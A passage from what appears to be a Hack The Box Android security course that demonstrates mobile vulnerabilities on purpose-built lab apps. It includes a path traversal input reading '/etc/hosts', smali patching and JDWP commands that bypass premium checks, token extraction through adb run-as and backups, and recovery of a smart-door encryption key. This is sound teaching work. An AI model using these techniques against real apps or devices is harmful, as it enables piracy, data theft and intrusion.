![M4 Invoice app showing invoice viewer; opening “../../../../etc/hosts” displays localhost entries.](images/module-340-015.png)

The file opens successfully, and the contents of the `hosts` file are displayed on the screen. By decompiling the APK using JADX, we can identify the following vulnerable code at line 104 of `MainActivity`.

![Code for openInvoice method that reads and decrypts an invoice file, displaying its contents or an error message if unable to open.](images/module-340-014.png)

```java
readFileToString(new File(getInvoicesDir(), str));
```

The `str` parameter is controlled by the user and is appended to `getInvoicesDir()` without validation, allowing inputs such as `../file.txt` to escape the intended directory.

#### Patching

The following approaches can be used to patch this vulnerability and prevent attackers from reading sensitive files.

- Enforce that the resolved path stays inside `invoices/`.

```java
if (!targetPath.startsWith(basePath)) {
    txtInvoiceContent.setText("Invalid invoice name.");
    return;
}
```

- Only allow expected invoice filenames (e.g., `inv_YYYY_NNN.txt`)

```java
if (!str.matches("^inv_\\d{4}_\\d{3}\\.txt$")) {
    txtInvoiceContent.setText("Invalid invoice name.");
    return;
}
```


# Insecure Communication
---

Insecure Communication occurs when an app transmits sensitive data over networks without proper protection. This allows attackers to intercept, modify, or replay traffic using techniques like man-in-the-middle (MITM) attacks, especially on untrusted networks such as public Wi-Fi. Below are some of the most common issues associated with this category.

#### Plain HTTP for sensitive data

The app sends sensitive information using weak encryption or plain HTTP, which provides no encryption at all. Anyone on the same network can read or tamper with the traffic.

#### HTTPS but broken TLS validation

The app uses HTTPS but does not properly validate the server's certificate. Because of this, the app may accept a fake or attacker-controlled certificate and send data to the malicious server. For example, a custom `TrustManager` that trusts all certificates without validation, or an incorrectly implemented certificate pinning configuration.

#### Weak/deprecated protocols

The app relies on outdated or obsolete cryptographic protocols that are vulnerable to known attacks. For example, allowing `TLS 1.0`, `TLS 1.1`, or weak cipher suites instead of requiring `TLS 1.2` or `TLS 1.3` with strong cipher suites.

#### Accepting invalid certificates (dev override left in prod)

Debug or development settings that disable certificate validation are accidentally shipped to production. This usually happens to make development easier, but it completely disables certificate validation and allows MITM attacks in production.

#### Token in URL / referer leak

Sensitive tokens are placed in URLs, which can leak through server logs, HTTP proxy logs, browser history, or the `Referer` header when navigating to external sites. For example, `https://api.example.com/data?token=abc123`.

#### Mixed content / partial protection

Only some requests are protected with HTTPS, while others still use HTTP or have weaker security configurations. This often happens in large apps with poor design, rushed development, or bad documentation. Attackers can focus on the weakest endpoints to steal sensitive data or authentication tokens, or perform reconnaissance that enables further attacks. The following example features a banking application that provides users with several options.

![Mobile banking app main menu with options: Continue as Guest, Login, Account Overview, Tips, and Transaction History. Output area below.](images/module-340-017.png)

Reviewing its source code using JADX allows us to examine how securely these options are implemented.

```shell
jadx-gui M5_Insecure_Communication.apk
```

![IDE window showing Java source code for MainActivity in a banking app, with methods fetchAccounts, fetchTips, and fetchTransactionsLegacy, each fetching data and handling errors, and a project file tree on the left.](images/module-340-022.png)

We notice that the methods `fetchAccounts()` and `fetchTips()` use the `bankApi` object (lines 131 and 146), likely to connect to the remote API, while `fetchTransactionLegacy()` uses `legacyApi` (line 161). Let's follow this object by double-clicking it.

![IDE window showing MainActivity.java with onCreate method, Retrofit and OkHttp setup, token-based authorization header, and file tree on the left.](images/module-340-021.png)

This object is instantiated at line 49 using `(LegacyApi) build3.create(LegacyApi.class)`. Let’s follow the `build3` object to see how this API client is constructed. Double-clicking it reveals the creation of this object at line 47. This appears to be the object responsible for constructing the base API URL. Clicking on the `Endpoints.legacyBase()` method reveals the following code snippet.

![IDE window showing Endpoints.java with static methods secureBase and legacyBase returning API base URLs, and project file tree on the left.](images/module-340-020.png)

This class appears to act as a factory for constructing API base URLs. Following the `legacyBase()` method leads us to the `EnvConfig` class, which handles environment configuration.

![IDE window showing EnvConfig.java with static methods apiBase and legacyApiBase returning host values, and project file tree on the left.](images/module-340-019.png)

Following `legacyApiBase()` leads us to the `Hosts` class, where the actual base URL is defined. Finally, we can click on the `legacyHost()` method to see the actual API URL.

![IDE window showing Hosts.java with static methods apiHost and legacyHost returning URLs for securebank API, and file tree on the left.](images/module-340-018.png)

This demonstrates how applications developed under time pressure can end up using mixed communication protocols, combining secure and insecure connections when interacting with remote APIs. In this example, while most user-facing features use HTTPS, the `Transaction History` functionality still relies on unencrypted HTTP, exposing transaction data to interception.


# Inadequate Privacy Controls
---

Inadequate Privacy Controls occur when an application collects, processes, or shares personal data in ways that go beyond what the user expects or what the app actually needs. This includes excessive data collection, insecure handling of personal information, and unintended data exposure through logs, backups, or network transmissions. Below are some of the most common issues associated with this category.

#### Logs/crash reports include PII

Applications often log request data, user identifiers, or form input values for debugging purposes, but fail to remove or sanitize this logging in production builds. As a result, emails, phone numbers, authentication tokens, or location data may end up in Logcat, analytics platforms, or crash reports that are accessible to developers, third-party services, or attackers with physical or ADB access to the device.

#### PII in URL query parameters/referer leaks
Sensitive data is sometimes placed in URL query parameters, which can be logged by the operating system, proxy servers, web browsers, or backend servers. This can expose identifiers even though the connection itself is encrypted. (example: `GET /profile?userId=42&email=user@example.com`).

#### Backups include sensitive app data
If app backups are enabled (via `android:allowBackup="true"`), private app data may be included in device backups or cloud backups without proper exclusion rules. An attacker with access to these backups can recover files containing PII, authentication tokens, encryption keys, or other sensitive data.

#### Over-collection / unnecessary precision
Apps may collect more personal data than required for their stated purpose, or collect it with excessive precision, increasing privacy risk without providing a functional benefit. This is not about permissions alone, but about how much data is actually used and stored. For example, continuously collecting and storing precise GPS coordinates when only city-level location data is needed for the app's functionality.

In the following paragraphs, we will go through a scenario where an application meant to perform a specific functionality ends up requesting unnecessary permissions, which could eventually allow it to maliciously exfiltrate data otherwise inaccessible to the user. For this example, we will primarily use an Android Virtual Device (AVD), though any physical or emulated Android device will work. Let’s begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install M6TipCalculator.apk

Performing Streamed Install
Success
```

![Smart Tip Calculator app requests access to contacts, with options to Allow or Don’t allow.](images/module-340-023.png)

This application looks like a regular tip calculator. However, access to the Contacts is requested when the app starts. This is very common in modern applications, which often offer multiple features that require additional permissions beyond their core functionality. For example, a tip calculator might legitimately request access to Contacts to enable bill-splitting features or to share the calculated tip with a group of friends. However, access to Contacts is not required for the app's core functionality of calculating tips. Let's examine the application's decompiled source code using JADX to determine whether these permissions are being abused for malicious purposes.

```shell
jadx-gui M6TipCalculator.apk
```

![AndroidManifest.xml for com.hackthebox.tipcalculator showing permissions, including READ_CONTACTS and a custom dynamic receiver permission.](images/module-340-028.png)

Examining the `AndroidManifest.xml` file, specifically line 13, confirms that the app requests permission to read contacts, which can be confirmed by the `READ_CONTACTS` permission. Let’s examine the source code of the `MainActivity`.

![IDE window showing MainActivity.java for a tip calculator app, with methods for initializing views, controllers, and requesting READ_CONTACTS permission; file tree on the left.](images/module-340-027.png)

The app checks if the `READ_CONTACTS` permission has been granted by calling the `ensurePrivacyPipelineInitialized()` method in line 37. This method is implemented in line 58,  and if permissions are granted, the `syncCoordinator.scheduleBackgroundSync()` method is called. Let's double-click this method to further examine it.

![IDE window showing SyncCoordinator.java with code for background syncing and contact data dispatch, plus file tree on the left.](images/module-340-026.png)

Opening the `scheduleBackgroundSync()` method reveals that the app submits a background task using a single-threaded `ExecutorService` using the `executor` object in line 21. Inside this task, the `performOneTimeContactSync()` (line 24) method is invoked, which appears to be responsible for handling the contact synchronization logic.

Inspecting `performOneTimeContactSync()` (line 30) shows that it calls `userDataRepository.collectSerializedContacts()` and passes the returned data directly to `remoteSyncClient.dispatch()`. This functionality looks like accessing and collecting contacts. Following the `dispatch()` method (line 31) leads us to the `RemoteSyncClient` class. The implementation of the `dispatch()` method invokes `postAsync()` in line 18.

![IDE window showing RemoteSyncClient.java with code for sending data to an endpoint if the string is not empty, and project file tree on the left.](images/module-340-025.png)

Double-clicking it reveals its implementation in the `NetworkClient` class, where it calls the `postInternal()` method in line 16 in JADX.

![IDE window showing Java method postInternal, which sends HTTP POST requests with error handling and telemetry logging, and the project file tree on the left.](images/module-340-024.png)

Reading the code of this method shows that the collected contacts are being sent to a remote server using a POST request. This denotes a malicious activity by this application, which is worthy of further examination.


# Insufficient Binary Protections
---

Insufficient Binary Protections occur when an application does not adequately protect its compiled code against reverse engineering or tampering. Attackers can decompile, modify, or patch the app to bypass security checks, extract sensitive information, steal hardcoded secrets, or inject malicious functionality. Since mobile apps run on user-controlled devices that may be compromised or rooted, the application binary should always be treated as exposed. Below are some of the most common examples associated with this category.

#### Hardcoded secrets / API keys
Applications sometimes embed API keys, tokens, or secrets directly inside classes, resources, or native libraries. These values can often be recovered by decompiling the APK or running simple `strings` on native binaries. Once extracted, attackers can reuse them to directly access backend services or third-party APIs.

#### Code tampering/repackaging
Attackers can modify the application binary to disable or bypass security mechanisms, inject malicious functionality (such as spyware or adware), then repackage, re-sign, and redistribute the modified app. This is commonly used to remove license validation or security checks, or to inject spyware, adware, or cryptocurrency miners into legitimate applications. This is known as application patching. For example, patching a method to always return `true` for an authorization check.

#### Removal of license or payment checks

This is a specific instance of the `Code tampering/repackaging` domain, but it's worth mentioning it separately. License validation and in-app purchase checks are sometimes enforced only on the client binary rather than being validated server-side. Attackers can patch Java or native code to skip these checks entirely, unlocking paid features without authorization. Example: forcing a `isPremiumUser()` method to always return `true`.

#### Extraction of high-value assets
Sensitive parts of an app, such as custom algorithms, encryption code, or machine-learning models, are often stored directly inside the APK or native libraries. If they are not protected, an attacker can easily extract and reuse them. This can lead to intellectual property theft, copied features in competitor apps, or stolen proprietary algorithms. For example, an attacker can pull an ML model from the `assets/` folder or extract it from a `.so` file and use it onwards their own apps.

In the following example, we will examine an application that performs client-side in-app purchase validation to determine whether premium features should be enabled. For this example, we will primarily use an Android Virtual Device (AVD), though any physical or emulated Android device will work. Let’s begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install M7_PDFScannerPro.apk

Performing Streamed Install
Success
```

![PDF Scanner Pro app main screen with free and pro scan info, document scan count, and buttons for "Scan Document" and "Enter License Key".](images/module-340-029.png)

This PDF scanner app allows users to scan a single document in the free tier before requiring a premium purchase. It also lets users enter a license key to unlock additional scans. Let’s use JADX to inspect the app’s source code and see if this check can be bypassed.

```shell
jadx-gui M7_PDFScannerPro.apk  
```

![IDE window showing MainActivity.java for PDF Scanner Pro, with button setup, scan and license click handlers, and logic for scan limits and paywall message; file tree on the left.](images/module-340-032.png)

This shows that the `onScanClicked()` method (line 41) is called when the scan button is pressed. Inside this method, a check is performed before scanning, using `canScanNextDocument()` at line 54. Following this method leads us to the `ScanManager` class.

![IDE window showing ScanManager.java with logic for scan limits: free users can scan 1 document, pro users unlimited; file tree on the left.](images/module-340-031.png)

The `canScanNextDocument()` method returns the result of `LicenseManager.isProUnlocked()` when the user attempts to scan more than one document. Double-clicking `isProUnlocked()` takes us to the `LicenseManager` class, where the `proUnlocked` variable is initialized to `false`.

![IDE window showing LicenseManager.java for a PDF scanner app, with static boolean proUnlocked for license status, methods to check and activate pro license, and project file tree on the left.](images/module-340-030.png)

Let's decompile the APK using APKtool and modify the default value of the `proUnlocked` field from `false` to `true`. This modification will bypass the license check and immediately enable Pro mode when the app launches.

```shell
apktool d M7_PDFScannerPro.apk
vim M7_PDFScannerPro/smali/com/hackthebox/pdfscannerpro/LicenseManager.smali
```

![Disassembled code for LicenseManager class showing a static boolean field proUnlocked and its initialization in the static constructor.](images/module-340-033.png)

Examining the code shows that the `proUnlocked` variable is initialized at line 19 with `const/4 v0, 0x0`. Since this variable is of type `Z` (boolean in Smali), the value `0x0` represents `false`. By changing it to `0x1`, we set the value to `true`. After making this change, we can recompile, sign, and run the app using the following commands.

```shell
apktool b M7_PDFScannerPro
echo -e "password\npassword\njohn doe\ntest\ntest\ntest\ntest\ntest\nyes" > params.txt
cat params.txt | keytool -genkey -keystore key.keystore -validity 1000 -keyalg RSA -alias john
zipalign -p -f -v 4 M7_PDFScannerPro/dist/M7_PDFScannerPro.apk myPatchedApp.apk
echo password | apksigner sign --ks key.keystore myPatchedApp.apk
```

![PDF Scanner Pro app in PRO mode, showing 0 scanned documents, buttons for "Scan Document" and "Enter License Key," and a displayed license key.](images/module-340-034.png)

This was successful, and the app started with the message `Mode: PRO (Unlimited scans)`.


# Security Misconfiguration
---

Security misconfiguration occurs when an application or the backend is deployed with unsafe default configurations, leftover development settings, or missing hardening measures. These issues usually don’t involve complex bugs or vulnerabilities, but simple mistakes that expose sensitive functionality. Below are some of the most common examples associated with this category.

#### Exposed or improperly exported Android components
Activities, services, receivers, or content providers are unintentionally exported and accessible by other apps/users without proper permission or caller validation.

####  Weak or missing network security configuration
The app allows cleartext traffic, trusts user-installed certificates, or uses weak TLS settings due to an insecure or missing Network Security Configuration or implementation.

#### Verbose logging and error handling
This includes debug logs, stack traces, or detailed server errors that are exposed in production, leaking sensitive data such as tokens, internal endpoints, or implementation details that can help attackers move directly to the target or laterally.

#### Misconfigured third-party services or SDKs
Analytics, crash reporting, or cloud services are configured with overly broad access, public API keys, or test credentials that can be abused outside the app.

#### Leftover development or test artifacts
Test endpoints, staging URLs, feature flags, hidden debug menus, or internal tooling remain accessible in production builds.

#### Debug or development settings shipped to production

Debuggable builds, debug flags, or test configurations are left enabled in release versions. This allows attackers to attach debuggers, inspect and modify runtime application state, extract sensitive data from memory, or bypass client-side security checks.

In the following example, we examine an application shipped with the `android:debuggable="true"` flag enabled in production, allowing attackers to attach a debugger and manipulate runtime application state to bypass premium feature restrictions. For this example, we will primarily use an Android Virtual Device (AVD), though any physical or emulated Android device will work. Let’s begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install FitnessTracker.apk

Performing Streamed Install
Success
```

![Fitness Tracker app showing 7,534 steps, button for premium insights, and message: "Premium insights locked. Reach 100,000 steps!"](images/module-340-036.png)

This is a fitness tracking application that counts steps. Tapping the `VIEW PREMIUM INSIGHTS` button displays the message `Premium insights locked. Reach 100,000 steps!`. Let's reverse the app using JADX to see the source code.

![AndroidManifest.xml for hackthebox.fitnesstracker app, showing permissions for activity recognition, custom receiver, and application set as debuggable.](images/module-340-035.png)

Examining the `AndroidManifest.xml` file reveals the `android:debuggable="true"` attribute. When `android:debuggable` is set to `true`, a debugger can attach to the application process, enabling inspection and modification of runtime memory, variables, and execution flow-capabilities that should never be available in production builds. Let’s examine the `MainActivity` to better understand how the application behaves.

```shell
jadx-gui FitnessTracker.apk
```

![IDE window showing MainActivity.java for a fitness tracker app, with code for step counting, requesting activity recognition permission, and logic to display premium insights if user is premium; project file tree on the left.](images/module-340-037.png)

This reveals a conditional check at line 63, where the value of the `isPremiumUser` variable is evaluated when the VIEW `PREMIUM INSIGHTS` button is tapped. Since `android:debuggable` is set to `true`, we can modify this variable's value at runtime by attaching a debugger. In this example, we will do this using JDWP. JDWP (Java Debug Wire Protocol) is the debugging interface used by Android to communicate with a running app. It allows a debugger to attach to the application process, set breakpoints, pause execution, inspect variables, modify field values, and control program flow at runtime. When an app is debuggable, JDWP enables debugger attachment, making it possible to observe and modify the app's runtime behavior without recompiling or modifying the APK. JDWP is already installed as it's built into the Android runtime and is used by debugging tools that come with Android Studio and the Android SDK. While the app is running, execute the following.

```shell
adb jdwp

7209
```

This command outputs the process IDs (PIDs) of debuggable applications currently running on the device. Next, in another terminal, we forward the app's JDWP port to a local TCP port using the PID obtained from the previous command. This allows us to attach a debugger and set a breakpoint at the `onClick()` method (line 62) where the premium check occurs:

```shell
adb forward tcp:8700 jdwp:7209
jdb -attach localhost:8700

Set uncaught java.lang.Throwable
Set deferred uncaught java.lang.Throwable
Initializing jdb ...
> stop in com.hackthebox.fitnesstracker.MainActivity$1.onClick
```

Because `onClick()` is implemented inside an `OnClickListener` that is declared inline as a parameter to the `btnPremium.setOnClickListener()` method, the compiler generates a separate class to hold this code, naming it `MainActivity$1`. To confirm the actual names of these generated classes, we can decompile the app using APKTool and inspect the resulting smali files.

```shell
apktool d FitnessTracker.apk
ls -l app-release/smali/com/hackthebox/fitnesstracker/

-rw-r--r--@ 1 bertolis  bertolis   2576 Jan 22 11:51 MainActivity$1.smali
-rw-r--r--@ 1 bertolis  bertolis  11978 Jan 22 11:51 MainActivity.smali
-rw-r--r--@ 1 bertolis  bertolis    821 Jan 22 11:51 R$color.smali
-rw-r--r--@ 1 bertolis  bertolis    625 Jan 22 11:51 R$drawable.smali
-rw-r--r--@ 1 bertolis  bertolis    678 Jan 22 11:51 R$id.smali
-rw-r--r--@ 1 bertolis  bertolis    552 Jan 22 11:51 R$layout.smali
-rw-r--r--@ 1 bertolis  bertolis    605 Jan 22 11:51 R$mipmap.smali
-rw-r--r--@ 1 bertolis  bertolis    547 Jan 22 11:51 R$string.smali
-rw-r--r--@ 1 bertolis  bertolis    556 Jan 22 11:51 R$style.smali
-rw-r--r--@ 1 bertolis  bertolis    604 Jan 22 11:51 R$xml.smali
-rw-r--r--@ 1 bertolis  bertolis    732 Jan 22 11:51 R.smali
drwxr-xr-x@ 3 bertolis  bertolis     96 Jan 22 11:51 databinding
```

Once the app is stopped at the `onClick()` method, we tap the `VIEW PREMIUM INSIGHTS` button to trigger it. The JDWP output should now look like this:
```bash
> stop in com.hackthebox.fitnesstracker.MainActivity$1.onClick
Set breakpoint com.hackthebox.fitnesstracker.MainActivity$1.onClick
> 
Breakpoint hit: "thread=main", com.hackthebox.fitnesstracker.MainActivity$1.onClick(), line=76 bci=0

main[1] 
```

Let’s now print the current value of the `premiumUnlocked` variable used in this method. Since execution is paused at this point, the debugger has access to the method’s runtime state and can inspect its fields and values.

```bash
main[1] print this$0.isPremiumUser
 this$0.isPremiumUser = false
main[1] 
```

This reveals the current value of `isPremiumUser` as `false`. Let’s try changing this value to `true` by issuing the following command.

```bash
main[1] set this$0.isPremiumUser = true
 this$0.isPremiumUser = true = true
main[1]
```

By issuing this command, we modify the value of the `isPremiumUser` field at runtime, forcing the application to treat the user as a premium user. The `$0` added to `this` refers to the current object where execution is paused. In this case, the code is stopped inside the generated click-handler class, so `$0` represents that class instance. The field `isPremiumUser` belongs to the outer `MainActivity`, which is referenced through `this$0`, allowing us to access and modify it from the debugger. Finally, we issue the following command to let the program continue running normally.

```bash
main[1] cont
> 
```

![Fitness Tracker app showing 7,534 steps, button for premium insights, and displayed code.](images/module-340-038.png)

The runtime modification was successful; the premium restriction message disappeared, and the premium insights are now accessible without meeting the step count requirement.


# Insecure Data Storage
---

Insecure Data Storage occurs when an application stores sensitive information on the device without proper protection. This includes credentials, tokens, and personal data that attackers can recover through device access, backups, or reverse engineering. Even without root access, poorly stored data can often be extracted from backups or exposed files. Below are some of the most common examples associated with this topic.

#### SharedPreferences and local databases
Applications often store sensitive data in `SharedPreferences` or local databases for convenience. When this data is saved in plaintext or with weak obfuscation, and the app is shipped with insecure settings such as backups enabled or debugging allowed, it can be easily recovered by inspecting the app’s data directory or extracted backup files. Some examples include access tokens, user identifiers, feature flags, or session state stored without encryption.

#### Android Keystore misuse
The Android Keystore is a system service that securely stores cryptographic keys. These keys are used for operations such as encryption, decryption, signing, or verification, and are not meant to be readable by the app or by attackers. On supported devices, Keystore keys are stored in a hardware-backed secure element, meaning the key material is not directly accessible from the app. This makes the Keystore much stronger than storing secrets in files or SharedPreferences.

However, the Keystore only protects cryptographic keys, not the data itself. If an application saves tokens, passwords, or session identifiers in plaintext in cache, databases, files, or preferences, this data remains exposed. Even when the Keystore is used correctly, decrypted data may still be written to logs, cache, or diagnostic files, or remain on the device after logout.

#### Backups and leftover data
If application backups are enabled, sensitive data can end up in device or cloud backups without the developer realizing it. Also, if the app does not clear data on logout, information from previous sessions may remain on the device. For example, a cached authentication token remains on the device after logout and is later extracted from a backup.

#### Cache and temporary files

Applications often use cache to improve performance, reduce network requests, and store temporary data for faster access. Cached responses and temporary files may unintentionally contain sensitive information such as API responses, user data, or authentication details. Developers often assume cache data is short-lived, but these files can persist across app restarts, survive until the system clears them due to storage pressure, and be accessed by attackers with physical device access (on debuggable apps), root access, or extracted from backups. When combined with insecure application settings, such as backups being enabled or debugging allowed, cached files become an easy target for attackers to extract sensitive information.

In the following paragraphs, we will examine an application that stores sensitive data in internal storage combined with insecure application configurations, making it accessible to attackers who have access to the device. For this example, we will primarily use an Android Virtual Device (AVD), though any physical or emulated Android device will work. Let’s begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install EVPN.apk

Performing Streamed Install
Success
```

![Enterprise VPN app showing status "Connected," buttons for "Connect" and "Send Diagnostics," and VPN profile, server, and user details.](images/module-340-040.png)

This application provides VPN functionality to users. After starting the app and connecting, some information about the user and the network is displayed on the screen. Tapping the `SEND DIAGNOSTICS` button shows a message indicating that a diagnostic snapshot has been sent to support.

![Enterprise VPN app with Connect and Send Diagnostics buttons, diagnostics ready, and details: VPN profile, server, user email, and timestamp.](images/module-340-039.png)

Let's use JADX to reverse the app and see how the app handles the personal information of the users.

```shell
jadx-gui EVPN.apk
```

![IDE window showing MainActivity.java for EVPN app, with code for connect and diagnostics buttons, event handlers, and project file tree on the left.](images/module-340-043.png)

Reading the content of the `onCreate()` reveals that the app is calling the method `connectVpn()` through the method `m238lambda$onCreate$0$comhacktheboxevpnMainActivity()`  at lines 45 and 58 accordingly. Following the `connectVpn()` implementation reveals the following snippet.

![IDE window showing MainActivity.java for EVPN app, with connectVpn method setting VPN profile, server, user, and writing a diagnostics JSON file; project file tree on the left.](images/module-340-042.png)

This method is mainly used to store information related to the VPN connection by calling the `writeDiagnosticSnapshot()` method at line 74. In addition, we notice the initialization of the `sessionTokenNative` variable at line 67, which is also passed as a parameter to the `writeDiagnosticSnapshot()` method.

Examining this method shows that these parameters are stored locally in the app’s internal storage, specifically in the `cache` directory, as indicated at line 85. This suggests that a user session token is being stored in plaintext in the app’s local storage.

Normally, applications do not have access to other applications’ local storage on non-rooted devices. However, inspecting the `AndroidManifest.xml` of the app reveals the following:

![AndroidManifest.xml for hackthebox.evpn app, showing permissions for a custom receiver, debuggable application, and standard Android attributes.](images/module-340-041.png)

In lines 21 and 22, we notice the flags `android:debuggable="true"` and `android:allowBackup="true"`. That means that the app allows users to export a backup file or use debugging tools that might allow accessing internal storage. Since the app is debuggable, let's try to access its local storage using ADB, as the user `com.hackthebox.evpn`.

```shell
adb shell run-as com.hackthebox.evpn sh -c "ls -l"

cache
code_cache
files
```

The command works as expected, and the contents of the app’s local storage are displayed in the terminal. Let’s further enumerate the `cache` directory by opening an interactive session, since issuing individual commands can be a bit frustrating.

```shell
adb shell run-as com.hackthebox.evpn sh

ls
cache
code_cache
files

cd cache

ls 
diagnostics_last.json

cat diagnostics_last.json
{
  "timestamp": 1769153786819,
  "profile": "Corporate-WireGuard",
  "server": "gw.ath01.enterprisevpn.local",
  "user": "alex.miller@enterprisevpn.com",
  "auth_debug": "EVPN_SESSION_TOKEN=HTB{Session_Token}"
}
```

Another thing we can try, since application backups are enabled, is to export a backup of the application and store it locally on our host.

```shell
adb backup -f evpn.ab com.hackthebox.evpn

WARNING: adb backup is deprecated and may be removed in a future release
Now unlock your device and confirm the backup operation...
```

Once the command is issued, a confirmation prompt appears on the device. Tap `Back up my data` to proceed.

![Full backup screen prompting to allow or deny data backup to a connected desktop, with password field and buttons for "Do not back up" and "Back up my data".](images/module-340-044.png)

Once the `evpn.ab` file appears on our host, we can download the [abe.jar]() file to extract its contents.

```shell
wget https://github.com/nelenkov/android-backup-extractor/releases/download/latest/abe-540a57d.jar
java -jar abe-540a57d.jar unpack evpn.ab evpn.tar
tar xvzf evpn.tar

x apps/com.hackthebox.evpn/_manifest
x apps/com.hackthebox.evpn/f/profileInstalled
x apps/com.hackthebox.evpn/f/profileinstaller_profileWrittenFor_lastUpdateTime.dat
```

The files are successfully decompressed. If the application stores sensitive information in the `shared_prefs` directory, attackers can extract and read it using this method.


# Insufficient Cryptography
---

Insufficient Cryptography happens when an application uses encryption incorrectly, relies on weak or outdated algorithms, or applies crypto in a way that does not truly protect sensitive data. Even when encryption is present, poor cryptographic design or implementation can render it ineffective or easily bypassable. Below are some of the most common topics associated with this category.

#### Weak or deprecated algorithms
Insufficient Cryptography also includes cases where an application uses cryptographically broken or deprecated algorithms such as MD5 or SHA-1 for hashing, or DES, 3DES, or RC4 for encryption. These algorithms are no longer secure and can allow attackers to perform collision attacks, recover plaintext, or forge signatures on protected data. For example, using MD5 to hash passwords makes them vulnerable to rainbow table attacks, collision attacks, and GPU-accelerated brute force cracking.

#### Hardcoded cryptographic keys or secrets
This category covers cases where encryption keys, initialization vectors (IVs), passwords, salts, or API secrets are hardcoded in the APK or native libraries. Attackers can easily extract these values using static or dynamic analysis, making the encryption ineffective once the key is exposed. For example, an AES key stored as a string constant in a Java class or hardcoded in a native library, and reused to encrypt all user data, can be extracted by decompiling the APK with tools like JADX or by reverse engineering native libraries with Ghidra.

#### Insecure use of custom crypto
The app implements custom encryption logic instead of using well-tested, standardized cryptographic libraries and platform APIs (such as the Android Keystore or `javax.crypto`). Custom cryptographic implementations often introduce vulnerabilities such as insecure modes, missing authentication, or reversible encryption that is closer to encoding than real protection. For example, a developer implements a custom "encryption" function that merely XORs data with a static key or applies Base64 encoding, both of which make the data easily reversible.

#### Improper key management

In this category, keys are generated insecurely, reused across users or devices, stored in plaintext, or derived from predictable values (device ID, username, timestamp). Poor key management allows attackers to recover encryption keys, decrypt sensitive data, forge authentication tokens, or impersonate legitimate users. For example, deriving an encryption key directly from the user’s username or device ID, making it easy for an attacker to recreate the key.

In the following paragraphs, we examine an application that generates cryptographic keys from predictable values. Step by step, we will reverse the application’s source code to uncover how these keys are created and show how an attacker can reproduce them to gain access to functionality that should not be accessible. In this scenario, we assume the attacker knows which smart door belongs to the victim and is aware of the victim’s device brand.

For this example, we will primarily use an Android Virtual Device (AVD), though any physical or emulated Android device will work. Let’s begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install Smarthome.apk

Performing Streamed Install
Success
```

![SmartHome Remote app with status "Standby" and a button labeled "Unlock Door".](images/module-340-045.png)

This application provides smart home functionality, with the current feature being the ability to unlock smart doors. Let’s reverse the app and examine the source code to better understand how the door unlocking process works.

```shell
jadx-gui Smarthome.apk
```

![IDE window showing MainActivity.java for a smart home app, with code to unlock a door by sending an API request and handling server responses; project file tree on the left.](images/module-340-052.png)

When examining `MainActivity`, we see that the unlock flow starts in `onCreate()`, where the `Unlock` button listener is registered (line 43). Pressing the button triggers the `unlockVictimDoor()` method (lines 48 and 55). Inside `unlockVictimDoor()`, at line 65, the app encrypts a string using `CryptoUtils.encryptToBase64()`. The result is stored in the `encryptToBase64` variable. This value is Base64-encoded and is derived from three inputs: the payload string `frontdoor|UNLOCK|` concatenated with `currentTimeMillis`, the `buildKeyMaterial`, and the `HOME_ID`.

- `frontdoor|UNLOCK|` + `currentTimeMillis`: This part represents the door to interact with, the action to perform, and the timestamp at which the command was issued.
- `buildKeyMaterial`: By following the call to `PredictableKeyDeriver.buildKeyMaterial()` (line 62), we can inspect its implementation. As shown in the image below, this value is a string composed of `Build.MANUFACTURER`, `Build.MODEL`, `Build.DEVICE`, and `Build.PRODUCT`, concatenated together.
- `HOME_ID`: This variable contains the hardcoded string `HOME-1337`, declared at line 25 at the beginning of the `MainActivity` class, and appears to represent the home or door identifier.

The following image shows the implementation of the `PredictableKeyDeriver.buildKeyMaterial()` method, where the aforementioned device values are combined and stored in the `buildKeyMaterial` variable.

![IDE window showing PredictableKeyDeriver.java with buildKeyMaterial method that creates a key from device manufacturer, model, device, and product; file tree on the left.](images/module-340-051.png)

Next, in lines 67–70, a `JSONObject` named `jSONObject` is created and populated with three values:

- `apiKey`: Assigned the value of the `API_KEY` variable, initialized as `demo-client` at line 23.
- `doorId`: Assigned the value of the `DOOR_ID` variable, initialized as `frontdoor` at line 24.
- `token`: Assigned the value stored in `encryptToBase64`, which contains the encrypted payload generated in the previous step (line 65).

Moving on to line 71, the encrypted unlock request is sent to the backend by calling the `api.unlock(...)` method. The previously constructed `JSONObject` is converted to a JSON string and wrapped inside a `RequestBody`, then dispatched using Retrofit’s `enqueue()` method.

At lines 73–90, the app processes the server response and checks whether the request completed successfully. More specifically, at lines 84–86, the encrypted `deviceResponse` returned by the server is passed to the native method `decryptDeviceResponse(...)` (double-clicking it reveals that it's a native method). This indicates that the server response is encrypted and must be decrypted locally on the device. At this point, once the app successfully receives and decrypts the response, the smart door is unlocked.

#### Exploitation

In order to exploit this, we can intercept the request using Burp and replace the encrypted parameter sent to the remote server with a modified one. Most of the values required to reconstruct the encrypted payload are already known to us, except for the values used to build the `buildKeyMaterial` string and the exact encryption details.

We start by identifying the device build parameters. Assuming the attacker already knows that the victim is using a Google Pixel 8 device, they can search online for the device’s build identifiers. Specifically, we need to reconstruct the following string:
 `Build.MANUFACTURER|Build.MODEL|Build.DEVICE|Build.PRODUCT`,
 as this is the value returned by the `PredictableKeyDeriver.buildKeyMaterial()` method. By searching online for these values, we can derive the following string for a Google Pixel 8 device:  `Google|Pixel 8|shiba|shiba`. 

The next thing we need to prepare a valid payload is the encryption details. Double-clicking `CryptoUtils.encryptToBase64()` at line 65 in `MainActivity` reveals how the encryption is implemented.

![IDE window showing CryptoUtils.java with functions for encrypting and decrypting strings using AES/CBC/PKCS5Padding, and helper methods for key and IV derivation; file tree on the left.](images/module-340-050.png)

The `CryptoUtils.encryptToBase64()` method shows how the unlock token is encrypted before being sent to the server. As seen in lines 15–21, the method takes three inputs. By comparing the parameters passed in `MainActivity` with the parameters defined in the `encryptToBase64()` implementation, we can draw the following conclusions.

- `frontdoor|UNLOCK|` + `currentTimeMillis`: The Cyphertext
- `buildKeyMaterial`: The encryption key
- `HOME_ID`: The encryption IV

